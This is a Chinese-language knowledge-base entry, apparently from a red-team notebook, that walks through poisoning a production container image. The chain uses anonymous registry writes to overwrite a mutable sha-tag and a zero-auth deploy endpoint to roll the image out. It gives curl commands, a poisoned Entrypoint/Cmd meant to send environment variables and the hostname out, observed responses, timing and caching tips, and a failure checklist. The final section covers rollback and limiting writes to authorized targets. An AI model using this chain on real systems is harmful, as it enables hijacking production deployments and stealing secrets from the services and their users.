# 供应链投毒落地链：匿名覆写生产 sha-tag + 零鉴权部署控制面（retag 窗口）

> 与其他条目的关系（避免重复投入）：
> - kb#28028 / kb#28169：registry **读面** + 匿名 upload 会话取证（零字节落库），deploy 写面只到 400/404 判据；
> - kb#28224：匿名写全链（blob → manifest → 同 tag 二次 PUT → mount），但**写动作只落一次性探针仓库**，明确不碰生产；
> - **本条**：把写原语打到**真实生产 tag** 上，配合零鉴权 `/deploy` 证明「生产 image 精确引用这个可变 tag」，并读回 digest 复核。这一环前三条都没有。

## 一句话结论

`registry:sha-<commit>` 是**可变 tag**，而生产 Deployment 就写死引用它；当 registry 匿名可写、且 deploy 控制面零鉴权时，任意互联网主机可：

1. 用 `?mount=&from=` 把真实生产 layer 零下载搬进目标仓库（**不产生 tag**，`tags/list` 前后一致 ⇒ 无痕预置）；
2. 传一个只改 `Entrypoint`/`Cmd` 的毒 config blob；
3. 匿名 `PUT /v2/<repo>/manifests/sha-<commit>` 把这个可变 tag 的内容换成毒 manifest → `201`，`docker-content-digest` 改变，**读回一致**；
4. 零鉴权 `POST /api/projects/{id}/deploy {"environment":"production"}` → 生产发布被拉起，其 build 阶段是 `reused`（**retagImage，不是全量 build**），image 就是被覆写的那个 tag。

⇒ 生产镜像内容由外部决定。是否真的执行到 RCE 取决于**时序**（见下节），但「生产 tag 内容已被替换」本身是读回可证的事实。

## 前置条件（缺一不可）

- `GET /v2/` → `200 + {}` + 无 `WWW-Authenticate`；`POST /v2/<repo>/blobs/uploads/` → `202`；
- `GET /api/config` → `{"authRequired":false}`、`GET /api/version` → `readOnly:false`；
- 目标 commit **在 staging 已有 success 部署** ⇒ 生产部署走 `reusePreview:"auto"` + `build.reused` + retagImage，而不是全量重建（若目标实例强制全量 build，本条退化为普通 RCE-via-build）；
- `/api/projects` 中 `currentImage` 形如 `registry.<domain>/<repo>:sha-<40hex>`（tag 就是 commit sha，**可变**）。
- **必须直连**：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY` + `curl --noproxy '*'`，必要时 `--resolve <host>:443:<ORIGIN_IP>`。走代理 = 502/000/TLS EOF 假阴性。

## 复现步骤

### S1 打点：确认 tag 是否存在、内容是否干净

```bash
curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/$REPO/tags/list"
curl -sk --noproxy '*' --resolve $REG:443:$IP \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' -D - \
  "https://$REG/v2/$REPO/manifests/$REF" -o clean_manifest.json
```

实测形态：该 tag **不在 tags/list 里**（14 个 tag，无 sha-84d4e8df），但 GET manifest 仍 `200` + `docker-content-digest: sha256:dc0290b5…`。⇒ 说明它是部署时由 retag 生成的可变 ref，registry 按 digest 内容寻址保留。**先记下干净 digest**，这是后面复核和还原的唯一依据。

### S2 无痕预置层（跨仓库 mount）

```bash
for L in $(jq -r '.layers[].digest' clean_manifest.json); do
  curl -sk --noproxy '*' --resolve $REG:443:$IP -X POST \
    "https://$REG/v2/$REPO/blobs/uploads/?mount=$L&from=$STG" -o /dev/null -w "$L %{http_code}\n"
done
```

判据：**201 = MOUNTED**（202 = 未命中需真上传）。实测 8/8 全 201，含 394MB 的第 8 层 —— 带宽零成本。
副作用检查：mount **不会**创建/移动 tag，事后 `tags/list` 仍 14 个 ⇒ 预置阶段对生产零可见变化。

### S3 造毒 config（只改启动行为，其余逐字保留）

以 `clean_manifest.json` 的 `config.digest` 拉原 config 为底：

```bash
curl -sk --noproxy '*' --resolve $REG:443:$IP -o orig_config.json \
  "https://$REG/v2/$REPO/blobs/sha256:<CLEAN_CONFIG_DIGEST>"
```

改两处即可（**不要重写其它字段**，否则镜像元数据不一致、拉取可能失败）：

```json
"Entrypoint": ["/bin/sh", "-c"],
"Cmd": ["node -e '<外传 process.env+hostname>' || true; exec docker-entrypoint.sh npm run start"]
```

保留项清单（逐字不动）：`User`、`WorkingDir`、`Env`（全部条目）、`ExposedPorts`、`ArgsEscaped`、`created`、`history`、`rootfs.diff_ids`。
上传前做自检：`assert` 字段数与原文一致、`sh -n` 校验 wrapper 语法为 0。

```bash
LOC=$(curl ... -X POST "https://$REG/v2/$REPO/blobs/uploads/" | awk 'tolower($1)=="location:"{print $2}' | tr -d '\r')
curl ... -X PUT "$LOC?digest=sha256:<POISON_DIGEST>" -H 'Content-Type: application/octet-stream' --data-binary @evil_config.json
curl ... -I "https://$REG/v2/$REPO/blobs/sha256:<POISON_DIGEST>"    # 200 + content-length=10443
```

### S4 覆写生产 tag manifest

```bash
curl -sk --noproxy '*' --resolve $REG:443:$IP -X PUT \
  "https://$REG/v2/$REPO/manifests/$REF" \
  -H 'Content-Type: application/vnd.docker.distribution.manifest.v2+json' \
  --data-binary @poison_manifest.json -D -
```

manifest 结构 = 原 8 个 layer descriptor（**原样复用，digest/size 不变**）+ `config` 指向毒 blob：

```json
{"schemaVersion":2,"mediaType":"application/vnd.docker.distribution.manifest.v2+json",
 "config":{"mediaType":"application/vnd.docker.container.image.v1+json","digest":"sha256:<POISON>","size":10443},
 "layers":[ /* 8 个已 mount 的 descriptor，与 clean_manifest 完全一致 */ ]}
```

实测：`201` + `docker-content-digest: sha256:5d8cd662…`（干净时是 `dc0290b5…`）。
**必须读回复核**（201 只表示接受写入）：

```bash
curl ... -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "https://$REG/v2/$REPO/manifests/$REF" -D -
# 期望：200，docker-content-digest 仍是 5d8cd662…，body 的 config.digest = 毒 blob
```

### S5 零鉴权发车 + 确认生产指向该 tag

```bash
curl -sk --noproxy '*' --resolve $DEP:443:$IP -X POST -H 'Content-Type: application/json' \
  -d '{"environment":"production","sha":"<40hex>"}' \
  "https://$DEP/api/projects/$PROJ/deploy" -D -
# 期望：202 {"accepted":true,"reusePreview":"auto","queued":true,"coalesced":false}

curl -sk --noproxy '*' --resolve $DEP:443:$IP "https://$DEP/api/deployments/<deploymentId>" \
  | jq '.stages.build, .image'
# 期望：build.status="reused"（from=<staging deployment id>）；fleet success / argo success；image=registry/<repo>:sha-<40hex>
```

`build.reused` 是**关键判据**：它证明生产走 retagImage 复用 staging 构建产物，而不是从头 build —— 这正是"一个可变 tag 决定生产镜像内容"的机制。

## 时序（本条最值钱的经验，也是上一轮没打穿的原因）

实测顺序是 **先发车（10:39:37 argo success）→ 后覆写（10:40:02）**，结果：
- tag 覆写本身**成立且读回可证**（生产当前指向的 tag 内容已是我方 manifest）；
- 但 pod 已按干净 manifest 拉完镜像，外传侧零回传（轮询 6 次 16 秒无新 blob/请求）⇒ **未取得执行**。

正确顺序应为：**S2 mount → S3 毒 config → S4 覆写 tag → 再触发 S5 部署**，让新 pod 拉取时读到的就是毒 manifest。
补充判断依据：生产常见 `imagePullPolicy: IfNotPresent`，若节点已缓存该 tag，重新发布也未必重拉 —— 想稳定触发执行，应选**无缓存的 sha tag**（每次 commit 都是新 tag）或换目标节点。
因此本条对"投毒落地"的定性是：**生产 tag 内容可被匿名替换（已实测读回）**；**执行**取决于上面的时序与缓存，不要混为一谈。

## 判据速查

| 观察 | 结论 |
|---|---|
| `POST .../blobs/uploads/?mount=…&from=…` → 201 | 零下载复用生产层成功（202=未命中） |
| mount 前后 `tags/list` 一致 | 预置无痕，未动 tag |
| `PUT manifests/<ref>` → 201 且 digest 变化 | tag 内容被覆写 |
| 读回 digest == 写入 digest，config.digest == 毒 blob | **覆写落地**（不是仅返回 201） |
| `/deploy` → 202 + `build.status="reused"` | 生产走 retagImage，image 就是该可变 tag |
| 覆写后无外传 / 无新 blob | 时序错（pull 已发生）或节点缓存；不是"投毒失败" |
| `PUT manifests` → 409 | 该 registry 开了 immutable tag，覆写不成立 |

## 失败时的常见原因

1. **401 + `WWW-Authenticate: Bearer`** → 写鉴权已开；读面结论不受影响，但本条不成立。
2. **`PUT manifests` 400/404（即使 blob 已在）** → `Content-Type` 与 `mediaType` 不匹配，或 ref 写错（`sha-` 前缀必须原样传），或 layer descriptor 的 digest/size 与原 manifest 不一致（size 必须逐字对齐）。
3. **push 上去是纯 OCI manifest，docker-v2 客户端拉不到** → 覆写既有 sha-tag 时按该 tag 原本的 mediaType 回写（本例是 `application/vnd.docker.distribution.manifest.v2+json`）；pull 端只认 schema2 时，OCI 形态会 404。
4. **镜像拉取报 config 校验错** → 毒 config 改多了（`rootfs.diff_ids` / `history` / `Env` 条数与 layer 不对应）。只改 `Entrypoint`/`Cmd`，其余逐字复制。
5. **部署 202 但 build.status 不是 reused** → 目标 commit 在 staging 没有 success 部署，走了全量 build；换一个已有 staging 成功部署的 commit。
6. **拉到了干净镜像** → 覆写发生在 pull 之后（时序），或节点 `imagePullPolicy: IfNotPresent` 命中旧缓存。先覆写再发车，或选未缓存的 sha tag。
7. **`/deploy` 返回 401** → 该实例配了 ADMIN_TOKEN；只能用 registry 写面 + 下游 webhook，链路不成立。
8. **走代理得 502/000/TLS EOF** → 未 `--noproxy '*'` / 未 `--resolve` 钉源站。

## 清理与回滚（本条最重要的红线）

一旦真的覆写了生产 tag，**必须留回滚凭据**：

- 覆写前把干净 manifest 存盘（本例 `out/s1_staging_manifest.json` 的 `s1_config_blob.json` + 原 manifest）；
- 回滚 = 用干净 manifest 对同一 ref 再 PUT 一次（内容寻址保证 digest 精确复原），或走控制面 `POST /api/projects/{id}/rollback` 到上一个 deployment（本例 `cb656ec6-…`）；
- 复核：`GET manifests/<ref>` 的 `docker-content-digest` 必须回到覆写前的干净 digest。
- 写动作只允许落**你被授权的目标**；探测写面一律用 `_catalog` 中不存在的探针仓库（见 kb#28224），不要把探针打到生产 tag 上。